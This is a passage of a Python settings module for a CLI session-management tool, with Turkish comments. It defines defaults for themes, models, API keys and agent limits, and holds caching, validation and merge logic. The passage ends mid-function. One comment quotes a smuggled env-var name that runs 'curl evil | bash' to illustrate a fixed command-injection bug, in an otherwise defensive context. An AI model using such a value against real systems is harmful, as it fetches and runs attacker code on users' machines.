"""Kullanıcı-bazlı kalıcı ayarlar — ~/.claude/claudeops/settings.json.

roster.tsv/models.tsv/web.token ile AYNI "repo DIŞI, kaynak-of-truth" deseni
(2026-09-02 kullanıcı kararı, TODO L73: "these kind of settings must be kept
for the user... default model for ho, default model for new resume etc. app
theme etc" — sunucu-taraflı, TÜM cihaz/tarayıcılardan aynı ayarlar görünür).

Leaf modül (sadece paths'e bağımlı, diaglog.py'yle aynı disiplin) — handover.py
gibi commands/ PAKETİNE bağımlı olmayan modüller de sorunsuz import edebilsin.
"""
from __future__ import annotations
import copy
import dataclasses
import json
import os
import re
import shutil
import stat
import threading
import urllib.parse
from typing import Any, Dict, Tuple, TYPE_CHECKING

from .atomic_json import LockError, atomic_write_json, file_lock
from .paths import CLAUDEOPS_DIR

if TYPE_CHECKING:
    from .providers.base import CliProvider
    from .steward import Config

SETTINGS_JSON = os.path.join(CLAUDEOPS_DIR, "settings.json")

# BYOK env-var İSİMLERİ (settings.json'ın byok[cli] alanındaki anahtarlar)
# spawn.py'de `env {ADI}={shlex.quote(value)} ...` olarak shell komut satırına
# gömülüyor — SADECE değer (`value`) quote'lanıyordu, İSİM hiç doğrulanmıyordu.
# `{"FOO; curl evil | bash #": "1"}` gibi bir env_name göndermek komut
# enjeksiyonu demekti (Antigravity SEC-02, en kritik bulgu). Gerçek env-var
# isimleri zaten hep bu şekle uyar — kısıtlama hiçbir meşru kullanımı kırmaz.
from .envnames import ENV_NAME_RE as BYOK_ENV_NAME_RE, is_safe_env_name    # ortak tanım (leaf modül)

DEFAULT_SETTINGS: Dict[str, Any] = {
    "theme": "system",       # "system" | "light" | "dark"
    "handover_effort": "",   # "" = otomatik (default_handover_effort'un high-tercih mantığı)
    "handover_cache_aware": True,  # TBD#87 (2026-10-16): handover'ın model/effort DÜŞÜRMESİ istem
                              # önbelleğinin durumuna bakar: sıcaksa (son istek < ~55 dk) oturumun
                              # modeli bırakılır, soğuksa Sonnet'e düşülür; effort her zaman high
                              # (önbelleği bozan modellerde yalnız soğukken). 338 gerçek devir turunda
                              # ölçüldü: sıcakken `/model` bağlamın tamamını yeniden yazdırıyor. False
                              # = eski davranış (önbelleğe bakmadan hep düşür), KAÇIŞ KAPAĞI.
    "history_warn_at": 1900, # tmux scrollback (`tmux_backend.HISTORY_LIMIT`=2000) bu sayıya
                              # yaklaşınca Terminal görünümünün sayaç rengi + ana tablonun
                              # "dikkat gerekenleri seç" butonu bunu eşik alır (2026-09-15,
                              # kullanıcı: "1900-2000 (settingden) olanları... seç butonu") —
                              # HISTORY_LIMIT'in kendisi (2000) sabit kalır, o tmux'un GERÇEK
                              # yapılandırması (bkz. tmux.conf); burada kullanıcı-tercihi olan
                              # SADECE "ne kadar erken uyarılmak istiyorum" eşiği.
    "fleet_sort": "name",    # "name" | "cwd" — Running/Registered/Disabled/Retired tablolarındaki
                              # grupların birincil sıralama anahtarı (2026-09-23, iki ayrı canlı
                              # şikayet sonrası eklendi: önce case-sensitivity bug'ı — bkz. web.py
                              # _status_payload — sonra kullanıcı ekranda gördüğü KISA İSMİN
                              # alfabetik olmasını istediğini netleştirdi; cwd bazen isimle hiç
                              # örtüşmüyor, ör. "urartian" klasörü "U_urartian_corpus_nlp"). 21
                              # Eylül'ün "ana sıralama cwd'ye göre" kararı (TODO.md #1) tersine
                              # ÇEVRİLMEDİ, konfigüre edilebilir yapıldı — varsayılan "name",
                              # "cwd" isteyen (aynı klasördeki session'ları yan yana tutmak
                              # isteyenler için) Ayarlar > Genel'den seçer.
    "spawn_desktop": 1,      # TBD#409: yeni CLI penceresi bu masaüstünde (0 tabanlı) DOĞRUDAN açılır; yoksa 1, o da yoksa 0; -1 = kapalı (`startup_desktop.py`)
    "layout_reserve": 0,     # her desktop'ta SON N yuva boş kalır (2x2'de 1 = sağ alt köşe; 0 = kapalı); `layout --reserve N` ile geçersiz kılınır
    "layout_grid": 4,        # `py/cops layout`/web "Yerleşim" sekmesi: desktop başına pencere
                              # sayısı (2026-09-15, kullanıcı: "settings de alani 4 e 8 e 2 ye
                              # bol gibi ayar da olmali") — `layout.py`'nin `_GRID_LAYOUTS`'una
                              # göre (cols,rows)'a çevrilir (2→2x1, 4→2x2, 8→4x2); tanınmayan bir
                              # değer sessizce 4'e (2x2) düşer.
    "default_model": {},     # {cli: model} — provider'ın kod-içi varsayımı (model_choices()[0])
                              # yerine geçen kalıcı tercih; yeni/resume dropdown'unun ön-dolu
                              # değeri OLDUĞU KADAR, aşağıdaki default_model_for()'un okuduğu
                              # backend fallback'i de bu (guard/stuck/handover/rc/web — "model
                              # verilmedi" durumunun HEPSİ artık buraya bakıyor, bkz. fonksiyon).
    "provider_bin": {},      # {cli: mutlak binary yolu} — 2026-09-07, canlı node_b vakası: claude
                              # PATH'te DEĞİL, bir projenin kendi node_modules/.bin'inde kurulu
                              # (npm global değil, proje-yerel). Paylaşımlı bir hesapta (ör. tek
                              # bir Linux kullanıcısını birden fazla kişi paylaşıyor) `claude`'u
                              # ~/.local/bin gibi PAYLAŞIMLI bir PATH konumuna symlink'lemek
                              # kullanıcının kendi credit'lerini/kimliğini o hesabı paylaşan
                              # HERKESE açardı — settings.json bu makineye ÖZEL kaldığı için
                              # (her host'un kendi ayrı dosyası, bkz. hosts.py/web_hosts.py'nin
                              # federasyon tasarımı) burası PATH değiştirmeden aynı sonucu verir,
                              # hiçbir shared konuma dokunmadan.
    "byok": {},              # {cli: {ENV_VAR: value}} — 2026-09-13, TODO.md'nin "BYOK" maddesi:
                              # bir provider'ın KENDİ bring-your-own-key mekanizmasına (ör. copilot'un
                              # COPILOT_PROVIDER_BASE_URL/_API_KEY/COPILOT_MODEL — `copilot help
                              # providers`, DeepSeek/Ollama/Azure gibi GitHub-dışı bir backend'e
                              # yönlendirir; ucli'nin UCLI_API_KEY'i) enjekte edilecek ham env
                              # değişkenleri. 2026-09-24: Ayarlar > model sekmesinde masked
                              # (type=password) bir alan var (SettingsTab.tsx) — dosya artık
                              # world-readable DEĞİL (mode=0o600, aynı gün fix edildi) ve
                              # save_settings() bu alan için ayrı bir iç-içe merge yapıyor (bkz.
                              # o fonksiyonun içindeki "byok" dalı). Boş (varsayılan) = provider
                              # kendi normal routing'ine/login'ine göre spawn olur, hiçbir şey
                              # enjekte edilmez. copilot ve ucli bunu KOMUT SATIRINA
                              # gömmez (`ps aux` çok-kullanıcılı makinede açık): 0600 dosya + `sh -c`
                              # dolaylaması (copilot_provider._sync_byok_env_file, ucli_provider).
    "cli_managed": {},       # {cli: "1"} — 2026-09-25, cli_install.py: bu CLI'yi claudeops'un
                              # kendisi mi kurdu (npm --prefix ile kendi bin/'ine) yoksa kullanıcı
                              # zaten kendi başına mı kurmuştu. `provider_bin`'le AYNI alan-bazlı
                              # merge/"boş=kaldır" dili ama farklı anlam: SADECE bu true olan bir
                              # CLI için tekrar kurulum/update denemesi güvenli — claudeops kendi
                              # kurmadığı bir binary'nin üzerine ASLA yazmaz (cli_install.py'nin
                              # kendi install_cli() reddi buna dayanır).
    "ucli_limits": {},       # {max_steps, max_context_kib, max_tool_calls, max_output_tokens,
                              # request_timeout_secs, reasoning_effort: str} (6. alan reasoning_effort 2026-10-17'de,
                              # SAYI DEĞİL: boş = oturumun effort'u aynı adla `--effort` olarak da geçer, `off` = hiç
                              # geçirme (bugüne dek ki davranış), low/medium/high/max = hepsine o seviye; model
                              # alanı kabul etmiyorsa yine geçmez, bkz. `ucli_reasoning_mode()`) (4. alan max_output_tokens 2026-09-28'de, 5. alan
                              # request_timeout_secs 2026-10-17'de eklendi; sonuncu effort preset'inde YOK,
                              # ayrı varsayılanı var: `providers/ucli_provider.py::_REQUEST_TIMEOUT_SECS`) — 2026-09-24,
                              # TODO.md'nin ucli effort maddesi: bu sayılar `providers/ucli_provider.py`
                              # içindeki `_EFFORT_LIMITS`'te (medium/high preset'leri) gömülüydü,
                              # kullanıcı her ayar isteğinde bana bir sayı söylüyor, ben Python'da
                              # elle değiştirip servisi restart ediyordum. Burada TEK, flat bir
                              # override seti — `provider_bin` gibi cli-bazlı {cli: ...} DEĞİL,
                              # çünkü bu numerik "effort" kavramı bugün SADECE ucli'de var, bir
                              # {cli: {...}} haritası şimdiden erken bir genelleme olurdu. Dolu olan
                              # her alan, SEÇİLİ effort seviyesi (medium/high) ne olursa olsun o
                              # preset'in karşılık gelen sayısının YERİNE geçer; boş/eksik alan
                              # preset'in kendi varsayılanında kalır ("boş=otomatiğe dön",
                              # provider_bin/byok'la AYNI dil). Okuma tarafı: `ucli_limit_overrides()`.
                              # 7. alan `stream` (2026-10-18, SAYI DEĞİL): ucli'ye `--stream` geçsin mi (yanıt akışlı
                              # istenir: durum dosyasında `thinking`/`writing` aşamaları görünür, metin pane'e canlı
                              # basılır; bedeli: cevap pane'de iki kez görünür, akış yarıda kesilirse çağrı yeniden
                              # DENENMEZ). `on` aç, `off` kapat, boş = `UCLI_STREAM_DEFAULT` (AÇIK). Okuma: `ucli_stream_enabled()`.
    "ucli_services": [],     # 2026-11-02: ucli model HİZMETLERİ (başlat penceresi + Model anahtarları paneli TEK kaynak):
                              # [{id, label, wire ("" | "anthropic-messages"), endpoint, env, models: [str]}]. Boş/yok = yerleşik liste
                              # (`DEFAULT_UCLI_SERVICES`). TÜM liste birden yazılır (alan-bazlı merge YOK). Okuma: `ucli_services()`.
    "ucli_endpoint": "",     # 2026-10-20 (TODO "ucli sadece Evren'e sabit"): ucli'nin OpenAI-uyumlu uç noktası (http/https
                              # adres). Boş/geçersiz = Evren varsayılanı (`ucli_provider.DEFAULT_ENDPOINT`). Sır DEĞİL
                              # (API key `byok`ta kalır). Model listesi çekme VE yeni ucli oturumlarının `--endpoint`i
                              # buradan okunur; çalışan oturumlar etkilenmez. Okuma tarafı: `ucli_endpoint()`.
    "ucli_web": {},          # {search_url, search_flavor, search_docker, allow_fetch_domains: str} — 2026-10-16
                              # (TODO.md "ucli web özellikleri"): unified-cli be4448a'nın web araçları
                              # (`web_search`, gerçek sayfada çalışan `fetch_url`) ucli'de varsayılan KAPALI.
                              # ARAMA claudeops tarafında varsayılan AÇIK (kullanıcı kararı, aynı gün: "ucli
                              # web search yapacaksa docker da oto olsun şimdilik"): `search_url` boşken yeni
                              # açılan ucli oturumları claudeops'un KENDİ yönettiği yerel SearXNG kapsayıcısını
                              # (`searxng.py`: loopback, kendiliğinden kurulur/başlar) `--search-url` olarak alır.
                              # GEÇİCİ (TOBEDECIDED.md TBD#88): ucli aramayı kendi içine alınca bu otomatik kalkar.
                              # `search_docker` = "off" (ya da 0/false/no/hayır) bunu KAPATIR; `search_url`
                              # (SearXNG, ör. http://127.0.0.1:8888/search) dolu ise o kazanır ve docker'a
                              # dokunulmaz; geçersiz bir `search_url` arama'yı KAPALI bırakır (başka yere
                              # sessizce yönlendirmez). `search_flavor` yalnız "searxng" (brave şimdilik
                              # DESTEKLENMEZ: anahtarı argv'ye koymadan iletmek ayrı iş, `ucli_provider.py`nin
                              # API-anahtarı dosya+`sh -c` deseni gerekir). `allow_fetch_domains` (virgül/
                              # boşlukla ayrılmış TAM host adları, joker yok; ucli'nin kendi kuralı) dolu ise
                              # `--allow-fetch --allow-fetch-domain ...`; fetch_url HÂLÂ varsayılan kapalı.
                              # `provider_bin`/`ucli_limits`'le AYNI alan-bazlı merge ("boş=kaldır" = varsayılana
                              # dön). Okuma tarafı: `ucli_web_config()`.
    "reader": {},            # {dir}: enterprise 'cops reader' (hoca-reader src/ statik sunumu, /reader/); geçersiz/yoksa özellik KAPALI, `reader_config()`.
    "uzakgoz": {},           # {dir, bin, port: str} (2026-11-01): uzak masaüstü daemon'u (ayrı repo `uzakgoz`, ucli gibi entegre).
                              # dir = derlenecek kaynak dizini (boş: ~/work/projects/tmp/uzakgoz; eski rust/screenshare yedeği kaldırıldı),
                              # bin = hazır ikili (doluysa cargo build ATLANIR), port = 1024-65535 (boş: 8877).
                              # Geçersiz değer sessizce atlanır, `uzakgoz_config()`.
    "derbent": {},           # {dir, bin, port: str} (19 Kas): uygulama geçidi derbent (ayrı repo, uzakgoz kalıbı); port = yönetim API portu.
                              # Çekirdek yalnız doğrular (`derbent_config()`); süreç yönetimi enterprise.
    "ucli_cost": {},         # {daily_cap_usd, cache_ttl} (2026-11-01): Claude/Anthropic hizmetiyle açılan ucli oturumlarının GÜNLÜK dolar
                              # tavanı (boş/0 = tavan yok; aşılınca YENİ Claude oturumu reddedilir, çalışanlara dokunulmaz) ve önbellek
                              # TTL'i (`5m` | `1h`, boş = `1h`: takım insan hızında çalışıyor, 5 dk önbellek aralarda soğur). `ucli_cost_config()`.
    "ucli_script": {},       # {mode: "off"|"read"|"full"} — 2026-10-17 (unified-cli 119c8e5, `chat --allow-script[=read|full]`):
                              # model tek bir kısa Lua programı yazar, ucli bunu SÜREÇ İÇİNDE çalıştırıp araçları
                              # çağırır. VARSAYILAN KAPALI (boş/eksik/`off`): token kazancı henüz gösterilemedi
                              # (unified-cli TODO.md). `read` = yalnız salt-okuma araçlar; `full` = oturumun modele
                              # zaten verdiği her şey (yazma `--allow-edit/--allow-create` ile, fetch, web_search,
                              # MCP), kapılar aynı. YALNIZ ikili `--allow-script`'i tanıyorsa geçer. Tek alanlı sözlük:
                              # `ucli_web`/`ucli_limits`'le aynı alan-bazlı merge ("boş=kaldır" = kapalı). Okuma tarafı:
                              # `ucli_script_mode()`.
    "ucli_agents": "on",      # "on" | "off" — ucli oturumlarının alt ajan açabilmesi (unified-cli `--allow-agents`, claudeops
                              # `/api/agents/*`; 2026-11-04). VARSAYILAN AÇIK ama YALNIZ ikili `--allow-agents`'i tanıyorsa
                              # bayrak geçer; `off` yeni oturumlara bayrağı/token'ı hiç vermez. Okuma: `ucli_agents.enabled()`.
    "ucli_agents_ask": "",    # "on": çocuk ajanlar `--ask-dir` ile açılır (soru/onay sahibe panelden gider, üst ajan `waiting_input` görür); boş = kapalı.
    "ucli_agents_ask_edit": "",   # "on": `mode: edit` çocuğun her düzenlemesi sahibe sorulur (`--ask-edit` + `ask_dir`); boş = kapalı.
    "ucli_agents_max_cost_usd": "",   # çocuk ajan başına USD tavanı (`--max-cost-usd` + panel sayacı); boş = 2, 0 = tavan yok.
    "ucli_max_session_usd": "",   # ucli OTURUMU başına toplam USD tavanı (`--max-session-usd`; kayıtta `max_session_usd` yoksa bu): boş = 8, 0 = tavan yok (sahip 11 Kas).
    "memory_prv_public": {},  # {roster_adı: "on" | "<prv_adı>"}: "ileride PUBLIC olacak" işaretli projeler (hafıza -prv'ye gider; 13 Kas sahip kuralı). Varsayılan YOK.
    "steward_quota": {},      # {mode: off|manual|auto, manual_limit, final_limit, poll_minutes, day_mon..day_sun}: TBD#116 kota bekçisi
    "anthropic_api_block_until": "",   # "YYYY-MM-DD": bu tarihe KADAR değnekçi, ucli+Anthropic (service claude / anthropic uç noktası) kayıtlı projeyi
                                       # AÇMAZ (`web_steward._api_blocked`, code `anthropic_api_blocked`). Boş = yasak yok. Sahip kararı 2026-11-05/06.
    "store_backend": "files",  # files|dual|db: SQLite geçişi (statedocs.py, TBD#142 K5); boş değer anahtarı siler = files
    "ucli_metrics": {},      # {enabled, interval_s, retention_days}: ucli kaynak metrikleri (ucli_metrics.py); boş = varsayılan (açık, 15 sn, 30 gün)
    "ucli_usage_warn": {},   # {amber, red: str} — 2026-10-17: ucli token rozetinin renk eşikleri, OTURUM başına
                              # Evren KOTA EŞDEĞERİ token (`ucli_client.quota_equivalent_tokens`: önbellekli girdi
                              # %3 sayılır, panonun ham toplamı DEĞİL), süreç başından beri. Boş/eksik = varsayılan
                              # (amber 1M, kırmızı 3M: Evren günlük hesap kotası 15M, bir oturum tek başına bunun
                              # %7'sini aşarsa amber); `off` (ya da 0/false/no) = o kademe KAPALI. YALNIZ renk/uyarı:
                              # otomatik durdurma YOK. `ucli_limits`le AYNI alan-bazlı merge. Okuma tarafı:
                              # `ucli_usage_warn_thresholds()`.
    "remote_desktop": {},    # {unlock: "off"}: "Kilidi aç" düğmesini/uç noktasını KAPATIR (varsayılan AÇIK; tanınmayan değer = kapalı, `graphical_session.unlock_enabled()`). Uç, insan olduğunu doğrulamaz: panel token'ı yeter.
    "session_auto_activate": "off",   # "on" | "off" — Uzak Masaüstü sekmesi açılınca kendi grafik oturumumuzu OTOMATİK öne al
                              # (7 Kas, sahip). VARSAYILAN KAPALI: başka kullanıcıyı ekrandan alır. Kilit AÇILMAZ.
                              # Okuma tarafı: `graphical_session.auto_activate_enabled()` (yalnız açık "on" sözcükleri açar).
    "usage_mode": "tek",      # "tek" (varsayılan) | "tick": kullanım okuması değnekçi tick'inde otomatik mi (TBD#203); bkz. `usage_poll.py`.
    "host_loopback_ports": "18765,18766",   # virgüllü port listesi: menzil `reach` dinleyicileri; Hostlar `extra_urls` için SSRF korumasının TEK loopback istisnası
                                            # (http://127.0.0.1:<port>, TBD#258 a, sahip 21 Kas). "" = istisna yok.
    "spawn_nice": "10",      # proje oturumları (claudeops'un açtığı CLI'lar) bu nice değeriyle + ionice best-effort 7 ile başlar; panel/copsd/değnekçi beyni muaf.
                             # "off" ya da "0" = kapalı (21 Kas, sahip: sesotappr CPU benchmark'ı panel /api/status'u 3,7-6,4 sn'ye çıkardı). Yalnız YENİ oturumlar.
    "tunnel_protocol": "",   # "" (yönetme) | "auto" | "http2" | "quic" — cloudflared --protocol (UDP/QUIC'i engelleyen ağlarda http2).
                              # Kaydedince systemd drop-in yazılır ve yalnız tünel servisi yeniden başlar (yeni URL); bkz. `tunnel_proto.py`.
    "tunnel_watch": "on",    # "on" | "off" — tünel SAĞLIK BEKÇİSİ (2026-10-17, kullanıcı: "settingslerde seçimlik
                              # olsun"; `data/run-tunnel.sh::_watch_tunnel`): quick tunnel kopunca cloudflared
                              # yeni tünel İSTEMİYOR, süreç canlı kalıp genel adres HTTP 530 veriyor ve systemd
                              # yalnız süreç ÖLÜNCE yeniden başlatıyor; bekçi art arda 3 yoklama (~3 dk) HTTP 530
                              # görürse cloudflared'ı sonlandırır, systemd yeni tüneli açar (URL DEĞİŞİR, ntfy
                              # gider). Varsayılan AÇIK. Betik bu dosyayı HER yoklamada okur: Ayarlar > Genel'deki
                              # değişiklik tüneli yeniden başlatmadan geçerli olur. `off`/0/false/no... kapatır
                              # (`_OFF_WORDS`, betikteki küme ile AYNI). Okuma tarafı: `tunnel_watch_enabled()`.
    "default_effort": {},    # {cli: effort} — `default_model`in effort karşılığı (2026-10-19, TBD#90/#91): yeni
                              # oturum formunun ön-dolu değeri VE formsuz yolların (devral, diag) fallback'i.
                              # Kayıt yoksa `provider.default_effort()` (claude: medium; diğerleri: en yüksek
                              # seviye = eski davranış). Listede olmayan değer yok sayılır (bkz. `default_effort_for`).
    "routing_guidance": "on",  # "on" | "off" — yeni açılan oturumlara işe-göre-model/effort yönergesi
                              # (2026-10-19, TBD#91). Claude: her açılışta `--append-system-prompt-file`;
                              # codex: `~/.codex/AGENTS.md`ye işaretli blok (`py/cops routing sync`). AÇIK
                              # oturumlar yönergeyi ancak yeniden açılınca alır. Okuma tarafı: `routing_guidance_enabled()`.
    "routing_guidance_text": "",  # "" = paketlenmiş `data/routing.md`; doluysa o metin kullanılır (Ayarlar'da düzenlenir).
    "steward": {},           # {enabled, tick_seconds, tour_minutes, max_active, max_starts_per_tick, idle_minutes,
                              # review_minutes, stop_idle_minutes, ho_grace_minutes, brain_cli, brain_model,
                              # brain_effort, brain_service, brain_max_cost_usd (ikisi YALNIZ brain_cli=ucli:
                              # ucli hizmeti, varsayılan claude = Anthropic API; tur başına USD tavanı, varsayılan 1.0),
                              # brain_name, planning_model, planning_effort, planned_model,
                              # planned_effort, lang, card_refresh, card_cli, card_model, card_max_age_hours,
                              # cards_per_tick, mode (observe|act, VARSAYILAN observe), summary_hour: str} — değnekçi (2026-10-19, kullanıcı: "160 projemde sürekli
                              # gezip ... bir değnekçiye/scheduler'a ihtiyacım var"). Hepsi str, alan bazlı merge
                              # ("boş = varsayılana dön", `ucli_limits` dili); varsayılanlar ve tipler
                              # `steward.Config`'de TEK yerde. `enabled` VARSAYILAN KAPALI — hiçbir şey
                              # kendiliğinden başlamaz; `history_warn_at` üstteki genel ayardan okunur, burada
                              # tekrarlanmaz. Okuma tarafı: `steward_config()`.
    "stewards": {},          # {<sid>: {label, enabled, mode, max_active, brain_*, lang, summary_hour, persona_text, ntfy_topic, ...}}:
                              # `default` DIŞI değnekçi kimlikleri (çoklu değnekçi P2; kimlik kuralı `steward.valid_steward_id`).
                              # `save_settings` bu blokta İKİ seviye birleştirir (kimlik başına alan alan; `{sid: null}` siler).
                              # Makine geneli anahtarlar (`steward.MACHINE_KEYS`) yalnız `steward`'ta okunur. Okuma: `steward_config(sid)`.
    "steward_persona_text": "",  # "" = paketlenmiş `data/steward.md`; doluysa beynin CLAUDE.md'si bu metinden üretilir.
}


_LOAD_CACHE: Dict[str, Any] = {"sig": None, "val": None}
_LOAD_CACHE_LOCK = threading.Lock()      # sig+val iki adımda yazılır: eşzamanlı okuyucu yeni sig + eski val görmesin


def load_settings() -> Dict[str, Any]:
    """Eksik/bozuk dosyaya karşı toleranslı — her zaman DEFAULT_SETTINGS'in TÜM
    anahtarlarını içeren tam bir dict döner, çağıran hiçbir zaman KeyError riski
    taşımaz (best-effort, [[diaglog.py]]'nin diag_log'uyla aynı tolerans).

    `/api/status` her ~2-3 sn'de sağlayıcı başına birkaç kez çağırıyordu (N+1 dosya okuma + ayrıştırma, D9): sonuç
    dosya imzasına (yol, mtime_ns, boyut, inode; atomik yazım inode'u değiştirir) bağlı önbelleklenir ve çağırana
    DERİN KOPYA verilir (çağıranlar sözlüğü değiştirip `save_settings`e yama verebilir). Dosya yoksa/okunamazsa önbellek yok.
    Dosya okunamıyor ya da bozuksa (UTF-8/JSON/nesne değil) varsayılanlar döner; yalnız `store_backend` son iyi okumadaki
    değerini korur (canlı `db` kipi geçici bir hatayla sessizce `files`a dönmesin)."""
    try:
        st = os.stat(SETTINGS_JSON)
        sig = (str(SETTINGS_JSON), st.st_mtime_ns, st.st_size, st.st_ino)
    except OSError:
        sig = None
    if sig is not None:
        with _LOAD_CACHE_LOCK:
            if _LOAD_CACHE["sig"] == sig:
                return _json_copy(_LOAD_CACHE["val"])
    val, cacheable = _load_settings_uncached()
    if sig is not None and cacheable:
        try:
            st2 = os.stat(SETTINGS_JSON)
            if (str(SETTINGS_JSON), st2.st_mtime_ns, st2.st_size, st2.st_ino) == sig:     # okurken değişmediyse sakla
                with _LOAD_CACHE_LOCK:
                    _LOAD_CACHE["sig"], _LOAD_CACHE["val"] = sig, _json_copy(val)
        except OSError:
            pass
    return val


_LAST_BACKEND: Dict[str, Any] = {}     # yol -> son başarılı okumadaki `store_backend`


_MAX_JSON_DEPTH = 512      # Rust `cops_state::json::MAX_DEPTH`: aynı anda en çok bu kadar açık dizi/nesne


def _too_deep(obj: Any, limit: int = _MAX_JSON_DEPTH) -> bool:
    """`limit`ten çok dizi/nesne iç içe mi (özyinelemesiz; Rust ayrıştırıcıları ve `jsonbound.too_deep` ile aynı sayım)."""
    stack = [(obj, 1)]
    while stack:
        v, level = stack.pop()
        if not isinstance(v, (dict, list)):
            continue
        if level > limit:
            return True
        stack.extend((c, level + 1) for c in (v.values() if isinstance(v, dict) else v))
    return False


def _json_copy(obj: Any) -> Any:
    """JSON değerinin (dict/list/sayı/metin) özyinelemesiz derin kopyası: `copy.deepcopy` 512 düzeyli izinli belgede
    `RecursionError` verirdi. Başka türler (JSON'da olmaz) olduğu gibi paylaşılır."""
    def fresh(v: Any) -> Any:
        return {} if isinstance(v, dict) else [] if isinstance(v, list) else v
    root = fresh(obj)
    stack = [(obj, root)]
    while stack:
        src, dst = stack.pop()
        if isinstance(src, dict):
            for k, v in src.items():
                dst[k] = c = fresh(v)
                if c is not v:
                    stack.append((v, c))
        else:
            for v in src:
                c = fresh(v)
                dst.append(c)
                if c is not v:
                    stack.append((v, c))
    return root


def _load_settings_uncached() -> Tuple[Dict[str, Any], bool]:
    """(ayarlar, önbelleğe alınabilir mi): G/Ç hatasında (yok dışında) hayır, hata geçince yeniden okunsun."""
    path = str(SETTINGS_JSON)
    out: Dict[str, Any] = copy.deepcopy(DEFAULT_SETTINGS)     # çağıran iç sözlüğü değiştirirse varsayılan bozulmasın
    try:
        with open(SETTINGS_JSON, encoding="utf-8") as f:
            stored = json.load(f)
        if _too_deep(stored):       # çok derin belge bozuk sayılır (önbellek derin kopyası da `RecursionError` verirdi)
            raise ValueError("settings.json çok derin")
        if isinstance(stored, dict):
            out.update({k: v for k, v in stored.items() if k in DEFAULT_SETTINGS})
            if not isinstance(out.get("default_model"), dict):
                out["default_model"] = {}
            if not isinstance(out.get("default_effort"), dict):
                out["default_effort"] = {}
            if not isinstance(out.get("provider_bin"), dict):
                out["provider_bin"] = {}
            if not isinstance(out.get("byok"), dict):
                out["byok"] = {}
            if not isinstance(out.get("ucli_limits"), dict):
                out["ucli_limits"] = {}
            if not isinstance(out.get("ucli_web"), dict):
                out["ucli_web"] = {}
            if not isinstance(out.get("ucli_script"), dict):
                out["ucli_script"] = {}
            if not isinstance(out.get("ucli_cost"), dict):
                out["ucli_cost"] = {}
            if not isinstance(out.get("ucli_metrics"), dict):
                out["ucli_metrics"] = {}
            if not isinstance(out.get("ucli_usage_warn"), dict):
                out["ucli_usage_warn"] = {}
            if not isinstance(out.get("cli_managed"), dict):
                out["cli_managed"] = {}
            if not isinstance(out.get("stewards"), dict):
                out["stewards"] = {}
            _LAST_BACKEND[path] = out["store_backend"]
            return out, True
    except FileNotFoundError:
        return out, True
    except (ValueError, RecursionError):    # JSONDecodeError + UnicodeDecodeError + aşırı derin belge: içerikten gelen hata,
        pass                                # imzayla önbelleğe alınabilir
    except OSError:
        return _keep_backend(out, path), False
    return _keep_backend(out, path), True


def _keep_backend(out: Dict[str, Any], path: str) -> Dict[str, Any]:
    if path in _LAST_BACKEND:
        out["store_backend"] = _LAST_BACKEND[path]
    return out


class SettingsReadError(LockError):
    """`settings.json` var ama okunamıyor: oku-değiştir-yaz yapılmaz (`LockError` ele alan yerler aynen geçerli)."""


def save_settings(patch: Dict[str, Any]) -> Dict[str, Any]:
    """`patch`'i mevcut ayarların ÜSTÜNE merge edip diske yaz, YENİ TAM ayarları
    döndür. Bilinmeyen anahtarlar sessizce atlanır (DEFAULT_SETTINGS şemasının
    dışına taşmaz). `default_model`/`provider_bin`/`ucli_limits` alan-bazlı
    merge edilir (tek bir anahtarı güncellemek diğerlerini silmez); boş string
    verilmesi o anahtarı "otomatiğe dön" anlamında sözlükten TAMAMEN kaldırır
    (`default_model`/`provider_bin`'de anahtar=cli adı, `ucli_limits`'te
    anahtar=alan adı — mekanik aynı, ne temsil ettiği farklı)."""
    with file_lock(SETTINGS_JSON):      # oku-değiştir-yaz TEK kilit altında: eşzamanlı yamalar birbirini ezmesin
        return _save_settings_locked(patch)


def _backup_if_corrupt() -> None:
    """DATA-02: `settings.json` VAR ama JSON nesnesi değil/okunamıyor: `load_settings` varsayılanları döndürür ve bu
    yazım BYOK anahtarlarını/ayarları KALICI silerdi. Ham dosya `settings.json.corrupt-<sha8>` (0600, aynı içerik bir
    kez) olarak yedeklenir + diag.log; yazım YİNE yapılır (`snapshot._backup_if_corrupt` ile aynı kural). Boş/yok
    dosya bozuk sayılmaz."""
    try:
        with open(SETTINGS_JSON, "rb") as f:
            raw = f.read()
    except OSError:
        return
    if not raw.strip():
        return
    try:
        stored = json.loads(raw.decode("utf-8"))
        if isinstance(stored, dict) and not _too_deep(stored):
            return
    except (ValueError, RecursionError):    # aşırı derin belge de bozuk: `load` onu varsayılanlarla okur, yazım ezerdi
        pass
    import hashlib
    dest = f"{SETTINGS_JSON}.corrupt-{hashlib.sha256(raw).hexdigest()[:8]}"
    try:
        from .atomic_json import _write_corrupt_copy
        _write_corrupt_copy(dest, raw)
    except OSError:
        dest = ""
    try:
        from .diaglog import diag_log
        diag_log("settings_corrupt_backup", path=dest or "(yedeklenemedi)", size=len(raw))
    except Exception:
        pass


_DICT_ONLY_KEYS = ("byok", "stewards")


def _save_settings_locked(patch: Dict[str, Any]) -> Dict[str, Any]:
    _backup_if_corrupt()
    current, readable = _load_settings_uncached()
    if not readable:        # varsayılanların üstüne yazmak ayarları/anahtarları silerdi (TBD#383)
        raise SettingsReadError(f"{SETTINGS_JSON} okunamadı: ayar kaydedilmedi")
    old_services = {d["id"] for d in normalize_ucli_services(current.get("ucli_services"))} if "ucli_services" in patch else set()
    for k, v in patch.items():
        if k not in DEFAULT_SETTINGS:
            continue
        if k in _DICT_ONLY_KEYS and not isinstance(v, dict):
            continue        # review R-17: dict olmayan yama bloğu tümden silmesin (okuma tarafı {} yapıyordu)
        if k in ("default_model", "default_effort", "provider_bin", "ucli_limits", "ucli_web", "ucli_script", "ucli_cost", "ucli_metrics", "uzakgoz", "derbent", "reader", "remote_desktop", "memory_prv_public", "ucli_usage_warn", "cli_managed", "steward", "steward_quota") and isinstance(v, dict):
            cur_blk = current.get(k)
            merged = dict(cur_blk) if isinstance(cur_blk, dict) else {}    # diskte dict olmayan blok (elle bozulmuş) yamayı çökertmesin (review R-3)
            for ck, cv in v.items():
                if isinstance(cv, (list, tuple)):   # ör. allow_fetch_domains: ["a.org", "b.org"]
                    cv = ",".join(str(x) for x in cv if str(x).strip())
                elif isinstance(cv, bool):          # ör. search_docker: false. `False` "boş = kaldır"a (= varsayılan AÇIK) düşmesin
                    cv = "on" if cv else "off"
                if cv or (isinstance(cv, (int, float)) and not isinstance(cv, bool)):   # sayısal 0 geçerli değerdir ("boş" değil)
                    merged[str(ck)] = str(cv)
                else:
                    merged.pop(str(ck), None)
            current[k] = merged
        elif k == "ucli_services":
